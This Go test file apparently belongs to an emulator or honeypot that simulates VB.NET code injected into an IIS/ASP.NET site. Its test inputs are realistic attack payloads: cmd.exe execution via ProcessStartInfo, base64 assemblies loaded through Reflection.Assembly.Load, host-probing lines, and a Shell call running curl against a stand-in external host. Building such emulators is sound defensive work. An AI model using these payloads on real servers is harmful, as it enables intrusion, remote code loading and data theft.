package winshell

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"maps"
	"slices"
	"strconv"
	"strings"
	"testing"
)

// vbSession is one session's requests to the site, as the core makes them: the host and the app
// domain carry over, and each reply's changes are laid over the app domain.
type vbSession struct {
	h   *Host
	app AppDomain
}

func (s *vbSession) send(req InjectRequest, code ...string) InjectResponse {
	req.Host, req.Tools, req.App = s.h, tools, s.app.Clone()
	req.Path = "/(S(ab12cd34ef56gh78))/x\u201c\u2028" + strings.Join(code, "\u2028") + "\u2028'" + webadminPath
	r := Inject(req)
	s.app.Apply(r.App)
	return r
}

// HttpRuntime.Cache keeps values between requests: a string, a ProcessStartInfo set up over three
// requests and then started, and text an uploader stores under a key it names.
func TestVBCache(t *testing.T) {
	s := &vbSession{h: testHost(t)}
	r := s.send(InjectRequest{Form: map[string]string{"d": "whoami /all"}}, `HttpRuntime.Cache("qin")=HttpContext.Current.Request.Form("d")`,
		`HttpContext.Current.Response.Write("Q_SUB")`)
	if r.Body != "Q_SUB" || r.Error != "" || len(r.Unparsed) > 0 || s.app.Cache["qin"].Text != "whoami /all" {
		t.Fatalf("store: %+v %+v", r, s.app)
	}
	read := []string{"Dim r=HttpContext.Current.Response", `r.Write(CType(HttpRuntime.Cache(HttpContext.Current.Request.Headers("X-K")),String))`}
	r = s.send(InjectRequest{Headers: map[string]string{"x-k": "qin"}}, read...)
	if r.Body != "whoami /all" || len(r.Unparsed) > 0 || !slices.Equal(r.Inputs, []Input{{"header", "X-K"}}) {
		t.Errorf("read: %+v", r)
	}
	for _, k := range []string{"nope", "QIN"} { // not there (keys are case-sensitive): Nothing, written as ""
		if r = s.send(InjectRequest{Headers: map[string]string{"x-k": k}}, read...); r.Body != "" || r.Error != "" || len(r.Unparsed) > 0 {
			t.Errorf("key %s: %+v", k, r)
		}
	}
	// HttpContext.Current.Cache is the same cache: Insert replaces a value, Add keeps it, Remove drops it.
	r = s.send(InjectRequest{}, `HttpContext.Current.Cache.Insert("qin", "two")`, `HttpRuntime.Cache.Add("qin", "three", Nothing, DateTime.MaxValue, TimeSpan.Zero, 0, Nothing)`,
		`HttpContext.Current.Response.Write(HttpContext.Current.Cache("qin") & HttpRuntime.Cache.Count)`, `HttpRuntime.Cache.Remove("qin")`)
	if _, left := s.app.Cache["qin"]; r.Body != "two1" || len(r.Unparsed) > 0 || left {
		t.Errorf("insert, add, remove: %+v %+v", r, s.app)
	}
	// Storing Nothing raises ArgumentNullException.
	if r = s.send(InjectRequest{}, `HttpRuntime.Cache("n")=Nothing`); r.Error != "Value cannot be null.\r\nParameter name: value" {
		t.Errorf("nothing: %+v", r)
	}

	// A ProcessStartInfo in the cache: made, changed through a variable, then started from the cache.
	s.send(InjectRequest{Headers: map[string]string{"x-a": "/c whoami"}}, `HttpRuntime.Cache("pi")=New Diagnostics.ProcessStartInfo("cmd",HttpContext.Current.Request.Headers("X-A"))`)
	ranCmd := func(r InjectResponse) bool {
		return slices.ContainsFunc(r.Events, func(e Event) bool { return strings.HasSuffix(e.Image, `\cmd.exe`) })
	}
	if r = s.send(InjectRequest{}, `Dim s=HttpRuntime.Cache("pi")`, `s.UseShellExecute=False`, `s.RedirectStandardOutput=True`); len(r.Unparsed) > 0 || ranCmd(r) {
		t.Fatalf("set: %+v", r)
	}
	r = s.send(InjectRequest{}, `Dim p=Diagnostics.Process.Start(HttpRuntime.Cache("pi"))`, `HttpContext.Current.Response.Write(p.StandardOutput.ReadToEnd())`)
	if r.Body != "iis apppool\\bwpay\r\n" || len(r.Unparsed) > 0 || !slices.ContainsFunc(r.Events, func(e Event) bool { return e.Cmdline == "cmd.exe /c whoami" }) {
		t.Errorf("start: %+v", r)
	}

	// The uploader: the body's text stored under the key Request("k") names, its length written back.
	body := "h\u00e9llo"
	r = s.send(InjectRequest{Query: map[string]string{"k": "up"}, Body: &InjectBody{Length: int64(len(body)), Read: len(body), Text: body}},
		`Dim c=HttpContext.Current,q=c.Request,s=Text.Encoding.UTF8.GetString(q.BinaryRead(q.ContentLength)):c.Cache(q("k"))=s:c.Response.Write(s.Length):c.Response.End`)
	if r.Body != "5" || len(r.Unparsed) > 0 || s.app.Cache["up"].Text != body || !slices.Equal(r.Inputs, []Input{{"query", "k"}}) {
		t.Errorf("upload: %+v %+v", r, s.app.Cache["up"])
	}
}

// Assembly.Load of bytes an earlier request stored loads them as the request body's would be: a
// .NET assembly loads (nothing in it runs), Nothing raises ArgumentNullException, a key that is not
// there is unparsed, text is no image.
func TestVBCacheLoad(t *testing.T) {
	s := &vbSession{h: testHost(t)}
	asm := dotnetPE(0x8664, "lab-cache")
	sum := sha256.Sum256(asm)
	r := s.send(InjectRequest{Form: map[string]string{"d": base64.StdEncoding.EncodeToString(asm)}},
		`HttpRuntime.Cache("pb")=Convert.FromBase64String(HttpContext.Current.Request.Form("d"))`, `HttpContext.Current.Response.Write("B_OK")`)
	if c := s.app.Cache["pb"]; r.Body != "B_OK" || c.Kind != "bytes" || c.SHA256 != hex.EncodeToString(sum[:]) || c.Size != len(asm) || c.Exe == nil || !c.Exe.DotNet {
		t.Fatalf("store: %+v %+v", r, c)
	}
	r = s.send(InjectRequest{}, `Dim a=Reflection.Assembly.Load(HttpRuntime.Cache("pb"))`, `a.CreateInstance("Lab.Agent")`, `HttpContext.Current.Response.Write("Q_OK")`)
	if r.Body != "Q_OK" || r.Error != "" || len(r.Unparsed) > 0 || r.Class != "loader" || len(r.Loads) != 1 {
		t.Fatalf("load: %+v", r)
	}
	if l := r.Loads[0]; l.Source != "code" || l.Cache != "pb" || !l.OK || l.SHA256 != hex.EncodeToString(sum[:]) || l.Size != len(asm) {
		t.Errorf("load: %+v", l)
	}
	if !slices.Equal(r.Invokes, []Invoke{{Call: "CreateInstance(Lab.Agent)", SHA256: hex.EncodeToString(sum[:])}}) {
		t.Errorf("invokes: %+v", r.Invokes)
	}
	// A key that is not there (here its store was not read) is unparsed, so the ack after it is
	// written; Nothing itself raises ArgumentNullException.
	r = s.send(InjectRequest{}, `HttpRuntime.Cache("zz")=SomeUnknown("x")`, `Reflection.Assembly.Load(HttpRuntime.Cache("zz"))`, `HttpContext.Current.Response.Write("Q_OK")`)
	if r.Body != "Q_OK" || r.Error != "" || len(r.Unparsed) != 2 || len(r.Loads) != 0 {
		t.Errorf("missing: %+v", r)
	}
	if r = s.send(InjectRequest{}, `Reflection.Assembly.Load(Nothing)`); r.Error != "Value cannot be null.\r\nParameter name: rawAssembly" || len(r.Loads) != 0 {
		t.Errorf("nothing: %+v", r)
	}
	r = s.send(InjectRequest{}, `Diagnostics.Process.Start(HttpRuntime.Cache("zz"))`, `HttpContext.Current.Response.Write("P_OK")`)
	if r.Body != "P_OK" || r.Error != "" || len(r.Unparsed) != 1 || slices.ContainsFunc(r.Events, func(e Event) bool { return strings.HasSuffix(e.Image, `\cmd.exe`) }) {
		t.Errorf("start missing: %+v", r)
	}
	s.send(InjectRequest{}, `HttpRuntime.Cache("tx")="MZ text"`)
	r = s.send(InjectRequest{}, `Reflection.Assembly.Load(HttpRuntime.Cache("tx"))`)
	badImage(t, r, "7")
	if len(r.Loads) != 1 || r.Loads[0].Cache != "tx" || r.Loads[0].OK {
		t.Errorf("text: %+v", r.Loads)
	}
}

// The reflection the stage-2 tools use on what they load: types, methods, the entry point and
// CallByName are read and logged, and nothing runs.
func TestVBReflection(t *testing.T) {
	s := &vbSession{h: testHost(t)}
	asm := dotnetPE(0x8664, "lab-reflect")
	sum := sha256.Sum256(asm)
	sha := hex.EncodeToString(sum[:])
	s.send(InjectRequest{Form: map[string]string{"d": base64.StdEncoding.EncodeToString(asm)}}, `HttpRuntime.Cache("hpb")=Convert.FromBase64String(HttpContext.Current.Request.Form("d"))`)
	r := s.send(InjectRequest{}, `Dim t=Reflection.Assembly.Load(HttpRuntime.Cache("hpb")).GetExportedTypes()(0)`, `t.GetMethod("Go").Invoke(Nothing,Nothing)`,
		`HttpRuntime.Cache("pa")=Reflection.Assembly.Load(HttpRuntime.Cache("hpb"))`, `Dim a=HttpRuntime.Cache("pa")`,
		`a.EntryPoint.Invoke(Nothing,New Object(){New String(){"nopause"}})`, `HttpRuntime.Cache("bx")=CallByName(HttpRuntime.Cache("pa"),"CreateInstance",1,"Lab.X")`,
		`Dim r=HttpContext.Current.Response`, `r.Write(CallByName(HttpRuntime.Cache("bx"),"M",1))`,
		`r.Write(HttpRuntime.Cache("pa").GetType("Lab.Chain").GetMethod("Run").Invoke(Nothing,Nothing))`, `r.Write("done")`)
	if r.Body != "done" || r.Error != "" || len(r.Unparsed) > 0 || len(r.Loads) != 2 {
		t.Fatalf("%+v", r)
	}
	var calls []string
	for _, v := range r.Invokes {
		if v.SHA256 != sha {
			t.Errorf("call %s: hash %s", v.Call, v.SHA256)
		}
		calls = append(calls, v.Call)
	}
	if want := []string{"Go.Invoke", "EntryPoint.Invoke", "CreateInstance(Lab.X)", "Lab.X.M", "Lab.Chain.Run.Invoke"}; !slices.Equal(calls, want) {
		t.Errorf("calls %q, want %q", calls, want)
	}
	// A variable from an empty slot is Nothing: a call on it raises NullReferenceException.
	if r = s.send(InjectRequest{}, `Dim z=HttpRuntime.Cache("none")`, `z.EntryPoint.Invoke(Nothing,Nothing)`); r.Error != "Object reference not set to an instance of an object." {
		t.Errorf("null: %+v", r)
	}
}

// The app pool recycles: the cache empties and a built page's Shared Sub New runs again, from the
// assembly already built (no compiler runs).
func TestVBAppDomainRecycle(t *testing.T) {
	h := testHost(t)
	var app AppDomain
	path := frame("/(X(A))", "", "HttpRuntime.Cache(\u201ck\u201d)=\u201cv\u201d", "HttpContext.Current.Response.Write(\u201cran\u201d)")
	r := Inject(InjectRequest{Host: h, Path: path, Tools: tools, App: app.Clone()})
	app.Apply(r.App)
	if r.Body != "ran" || r.Cached || len(r.Events) == 0 || !strings.HasSuffix(r.Events[0].Image, "vbc.exe") || len(app.Inited) != 1 || app.Cache["k"].Text != "v" {
		t.Fatalf("first: %+v %+v", r, app)
	}
	if r = Inject(InjectRequest{Host: h, Path: path, Tools: tools, App: app.Clone()}); !r.Cached || r.Body != "" || len(r.Events) > 0 || r.App != nil {
		t.Errorf("again: %+v", r)
	}
	if r = Inject(InjectRequest{Host: h, Path: path, Tools: tools, App: &AppDomain{}}); r.Cached || r.Body != "ran" || len(r.Events) > 0 {
		t.Errorf("recycled: %+v", r)
	}
}

// The bounds: a string over cacheTextMax is not kept, and past AppCacheItems the oldest item goes.
func TestVBCacheBounds(t *testing.T) {
	var d AppDomain
	d.put("big", CacheItem{Kind: "string", Text: strings.Repeat("a", cacheTextMax+1)})
	if _, ok := d.Cache["big"]; ok {
		t.Error("kept a string over the bound")
	}
	for i := range AppCacheItems + 3 {
		d.put(fmt.Sprint("k", i), CacheItem{Kind: "string", Text: "v"})
	}
	if _, ok := d.Cache["k0"]; len(d.Cache) != AppCacheItems || ok || d.Cache[fmt.Sprint("k", AppCacheItems+2)].Text != "v" {
		t.Errorf("%d items, k0 kept %v", len(d.Cache), ok)
	}
	for i := range 4 {
		d.put(fmt.Sprint("w", i), CacheItem{Kind: "string", Text: strings.Repeat("b", cacheTextMax-1)})
	}
	if d.size() > AppCacheBytes {
		t.Errorf("%d bytes held", d.size())
	}
}

// One request that stores more than the bounds hold reports only what its view kept: its changes
// stay within the bounds (the sandbox's reply has a size cap), and laid over the session's app
// domain they give that view, also for an item stored before, stored again and then dropped.
func TestVBCacheChangeBounds(t *testing.T) {
	s := &vbSession{h: testHost(t)}
	s.send(InjectRequest{}, `HttpRuntime.Cache("old")="1"`, `HttpRuntime.Cache("keep")="2"`)
	code := []string{`Dim v=HttpContext.Current.Request.Form("d")`, `HttpRuntime.Cache("old")="3"`}
	for i := range 200 {
		code = append(code, fmt.Sprintf(`HttpRuntime.Cache("a%d")=v`, i))
	}
	r := s.send(InjectRequest{Form: map[string]string{"d": strings.Repeat("\x01", 65000)}}, code...)
	if r.App == nil || len(r.Unparsed) > 0 {
		t.Fatalf("%+v", r.Unparsed)
	}
	view := AppDomain{Cache: r.App.Put}
	if len(r.App.Put) > AppCacheItems || view.size() > AppCacheBytes {
		t.Errorf("changes hold %d items, %d bytes", len(r.App.Put), view.size())
	}
	if b, _ := json.Marshal(r); len(b) > 1<<20 {
		t.Errorf("reply %d bytes", len(b))
	}
	if keys := slices.Sorted(maps.Keys(s.app.Cache)); !slices.Equal(keys, []string{"a198", "a199"}) {
		t.Errorf("session's cache %q", keys)
	}
}

// A variable that holds the cache is the cache: an item set, read, inserted, counted and removed
// through it. A variable named Cache that holds a string hides the cache.
func TestVBCacheVariable(t *testing.T) {
	s := &vbSession{h: testHost(t)}
	r := s.send(InjectRequest{}, `Dim c=HttpContext.Current.Cache`, `c("z")="1"`, `c.Insert("y","2")`, `Dim d As System.Web.Caching.Cache=HttpRuntime.Cache`,
		`HttpContext.Current.Response.Write(c("z") & d.Get("y") & c.Count)`, `HttpContext.Current.Response.Write(d)`, `d.Remove("z")`)
	if _, left := s.app.Cache["z"]; r.Body != "122System.Web.Caching.Cache" || r.Error != "" || len(r.Unparsed) > 0 || left || s.app.Cache["y"].Text != "2" {
		t.Errorf("%+v %+v", r, s.app)
	}
	if r = s.send(InjectRequest{}, `Dim cache="text"`, `HttpContext.Current.Response.Write(cache)`); r.Body != "text" || len(r.Unparsed) > 0 {
		t.Errorf("string variable: %+v", r)
	}
}

// The engine's own bounds: nested single-line Ifs and CType past their depth, and cache bytes read
// as values past blobsMax, are not read.
func TestVBNestingBounds(t *testing.T) {
	ifs := func(n int) string {
		return strings.Repeat("If True Then ", n) + `HttpContext.Current.Response.Write("x")`
	}
	if r := inject(t, ifs(2)); r.Body != "x" || len(r.Unparsed) > 0 {
		t.Errorf("two Ifs: %+v", r)
	}
	if r := inject(t, ifs(ifDepthMax+2)); r.Body != "" || len(r.Unparsed) != 1 {
		t.Errorf("deep Ifs: %+v", r)
	}
	ctype := func(n int) string {
		return `HttpRuntime.Cache("k")="v"` + "\u2028HttpContext.Current.Response.Write(" + strings.Repeat("CType(", n) + `HttpRuntime.Cache("k")` + strings.Repeat(",String)", n) + ")"
	}
	if r := inject(t, ctype(3)); r.Body != "v" || len(r.Unparsed) > 0 {
		t.Errorf("three CTypes: %+v", r)
	}
	if r := inject(t, ctype(reflectDepth+2)); r.Body != "" || len(r.Unparsed) != 1 {
		t.Errorf("deep CTypes: %+v", r)
	}
	asm := dotnetPE(0x8664, "lab-blobs")
	blobs := func(n int) string {
		return `HttpRuntime.Cache("b")=Convert.FromBase64String(Request.Form("d"))` + strings.Repeat("\u2028"+`HttpContext.Current.Items("a")=HttpRuntime.Cache("b")`, n) +
			"\u2028" + `Assembly.Load(HttpContext.Current.Items("a"))`
	}
	form := map[string]string{"d": base64.StdEncoding.EncodeToString(asm)}
	if r := injectBody(t, nil, form, blobs(blobsMax)); len(r.Loads) != 1 || !r.Loads[0].OK {
		t.Errorf("%d reads: %+v", blobsMax, r)
	}
	if r := injectBody(t, nil, form, blobs(blobsMax+1)); len(r.Loads) != 0 || len(r.Unparsed) != 1 {
		t.Errorf("%d reads: %+v", blobsMax+1, r)
	}
}

// The values a probe reads: who the pool runs as, the bitness, the OS version, the worker's PID and
// the application's ID.
func TestVBProbeValues(t *testing.T) {
	h := testHost(t)
	h.Procs = append(h.Procs, Proc{PID: 4872, Name: "w3wp.exe", User: `IIS APPPOOL\bwpay`})
	r := Inject(InjectRequest{Host: h, Tools: tools, Path: "/(S(ab12cd34ef56gh78))/x\u201c\u2028" + strings.Join([]string{"Dim r=HttpContext.Current.Response",
		"Dim id=Security.Principal.WindowsIdentity.GetCurrent()",
		`r.Write("VB_S|u=" & id.Name & "|is64=" & Environment.Is64BitProcess & "|ver=" & Environment.OSVersion.Version.ToString() & "|pid=" & Diagnostics.Process.GetCurrentProcess().Id & "|app=" & HttpRuntime.AppDomainAppId)`,
		`r.Headers("X-Id")=System.Security.Principal.WindowsIdentity.GetCurrent().Name`}, "\u2028") + "\u2028'" + webadminPath})
	if r.Body != `VB_S|u=IIS APPPOOL\bwpay|is64=True|ver=10.0.17763.0|pid=4872|app=/LM/W3SVC/1/ROOT` || len(r.Unparsed) > 0 ||
		len(r.Headers) != 1 || r.Headers[0] != [2]string{"X-Id", `IIS APPPOOL\bwpay`} {
		t.Errorf("%+v", r)
	}
}

// A single-line If reads its condition: File.Exists, Not, and Else; its colons are its own.
func TestVBSingleLineIf(t *testing.T) {
	r := inject(t, strings.Join([]string{`Dim r=HttpContext.Current.Response,f="C:\Windows\Temp\lab.txt"`, `If System.IO.File.Exists(f) Then r.Write("early")`,
		`System.IO.File.WriteAllText(f,"hi")`, `If System.IO.File.Exists(f) Then r.Write(System.IO.File.ReadAllText(f)) : r.Write("!") Else r.Write("none")`,
		`If Not IO.File.Exists(f & "x") Then r.Write("|no") Else r.Write("|yes") : r.Write("?")`, `If r Is Nothing OrElse 1 > 2 Then r.Write("bad")`}, "\u2028"))
	if r.Body != "hi!|no" || len(r.Unparsed) > 0 || r.Error != "" {
		t.Errorf("%q %+v", r.Body, r)
	}
	if got := vbStatements(`If x Then a : b` + "\n" + `c : d`); !slices.Equal(got, []string{"If x Then a : b", "c", "d"}) {
		t.Errorf("split %q", got)
	}
}

// A request runs no more than maxStatements statements in all: the bodies of single-line Ifs, each
// split on its own, count toward the one bound.
func TestVBStatementBound(t *testing.T) {
	line := "If 1=1 Then " + strings.TrimSuffix(strings.Repeat(`HttpContext.Current.Response.Write("a"):`, 10), ":")
	r := inject(t, strings.TrimSuffix(strings.Repeat(line+"\u2028", 40), "\u2028"))
	if n := len(r.Body); n == 0 || n > maxStatements {
		t.Errorf("40 Ifs of 10 writes ran %d writes, want at most %d", n, maxStatements)
	}
}

// ProcessStartInfo's flags take 0 and 1 as VB converts them; a StringWriter given to
// Console.SetOut and kept in the cache collects what later requests write to the console.
func TestVBConversions(t *testing.T) {
	r := inject(t, strings.Join([]string{"Dim p=New Diagnostics.Process()", `p.StartInfo.FileName="cmd.exe"`, `p.StartInfo.Arguments="/c hostname"`,
		"p.StartInfo.UseShellExecute=0", "p.StartInfo.RedirectStandardOutput=1", "p.Start()", "HttpContext.Current.Response.Write(p.StandardOutput.ReadToEnd())"}, "\u2028"))
	if r.Body != "BWP-WEB01\r\n" || len(r.Unparsed) > 0 {
		t.Errorf("flags: %q %+v", r.Body, r)
	}
	s := &vbSession{h: testHost(t)}
	if r = s.send(InjectRequest{}, `Dim s=New System.IO.StringWriter()`, `HttpRuntime.Cache("csw")=s`, `Console.SetOut(s)`, `Console.Write("one")`); len(r.Unparsed) > 0 || s.app.Out != "csw" {
		t.Fatalf("set out: %+v %+v", r, s.app)
	}
	r = s.send(InjectRequest{}, `Console.WriteLine("two")`, `HttpContext.Current.Response.Write(CType(HttpRuntime.Cache("csw"),System.IO.StringWriter).ToString())`)
	if r.Body != "onetwo\r\n" || len(r.Unparsed) > 0 {
		t.Errorf("writer: %q %+v", r.Body, r)
	}
	r = s.send(InjectRequest{}, `HttpRuntime.Cache("pi")=New Diagnostics.ProcessStartInfo("cmd")`, `HttpContext.Current.Response.Write(CType(HttpRuntime.Cache("pi"),String))`)
	if r.Error != "Conversion from type 'ProcessStartInfo' to type 'String' is not valid." {
		t.Errorf("cast: %+v", r)
	}
	// A key over cacheKeyMax is not kept: the writer stays the request's own, and the app domain
	// holds no key past the bound (Console.Out included).
	r = s.send(InjectRequest{}, `Dim k="`+strings.Repeat("k", 2<<10)+`"`,
		`Dim w=New System.IO.StringWriter()`, `HttpRuntime.Cache(k)=w`, `Console.SetOut(w)`, `Console.Write("x")`, `HttpContext.Current.Response.Write(w.ToString())`)
	if r.Body != "x" || len(r.Unparsed) > 0 || s.app.Out != "" || (r.App != nil && r.App.Out != nil && len(*r.App.Out) > cacheKeyMax) {
		t.Errorf("long key: %q out %d bytes %+v", r.Body, len(s.app.Out), r)
	}
	d := AppDomain{}
	long := strings.Repeat("k", 2<<10)
	d.Apply(&AppChange{Out: &long})
	if d.Out != "" {
		t.Errorf("Apply kept a %d-byte Console.Out key", len(d.Out))
	}
}

// VB's Shell starts the program and gives its process ID at once: the reply does not wait, and the
// program shows in tasklist. With Wait True it gives 0 once the program has ended.
func TestVBShell(t *testing.T) {
	h := testHost(t)
	hdr := map[string]string{"x-c": "curl.exe http://203.0.113.7:8080/x"}
	path := func(code string) string {
		return "/(S(ab12cd34ef56gh78))/x\u201c\u2028" + code + "\u2028'" + webadminPath
	}
	r := Inject(InjectRequest{Host: h, Tools: tools, Headers: hdr, Path: path(`HttpContext.Current.Response.Write(Shell(HttpContext.Current.Request.Headers("X-C")))`)})
	pid, err := strconv.Atoi(r.Body)
	if err != nil || pid <= 0 || pid%4 != 0 || r.Sleep != 0 || len(r.Targets) == 0 {
		t.Fatalf("shell: %q sleep %v %+v", r.Body, r.Sleep, r)
	}
	if c := r.Changes[fmt.Sprint(procKey, pid)]; c.Run == nil || c.Run.Cmd != "curl.exe" || c.Run.End <= c.Run.Start {
		t.Errorf("process change: %+v", c)
	}
	if out := Run(h, "tasklist", tools).Stdout; !strings.Contains(out, "curl.exe") || !strings.Contains(out, " "+strconv.Itoa(pid)+" ") {
		t.Errorf("tasklist:\n%s", out)
	}
	r = Inject(InjectRequest{Host: h, Tools: tools, Headers: hdr, Path: path(`HttpContext.Current.Response.Write(Shell(HttpContext.Current.Request.Headers("X-C"), 0, True))`)})
	if r.Body != "0" || r.Sleep == 0 {
		t.Errorf("wait: %q sleep %v", r.Body, r.Sleep)
	}
	// Past shellProcsMax started programs the session keeps no more, but each Shell still gives a PID.
	h = testHost(t)
	n := shellProcsMax - len(h.Started) + 2
	r = Inject(InjectRequest{Host: h, Tools: tools, Path: path(strings.Join(slices.Repeat([]string{`HttpContext.Current.Response.Write(Shell("whoami") & ",")`}, n), "\u2028"))})
	kept := 0
	for p := range r.Changes {
		if strings.HasPrefix(p, procKey) {
			kept++
		}
	}
	pids := strings.Split(strings.TrimSuffix(r.Body, ","), ",")
	if kept != n-2 || len(h.Started) != shellProcsMax || len(pids) != n || slices.ContainsFunc(pids, func(p string) bool { v, err := strconv.Atoi(p); return err != nil || v <= 0 }) {
		t.Errorf("cap: %d kept, %d started, pids %q", kept, len(h.Started), pids)
	}
}
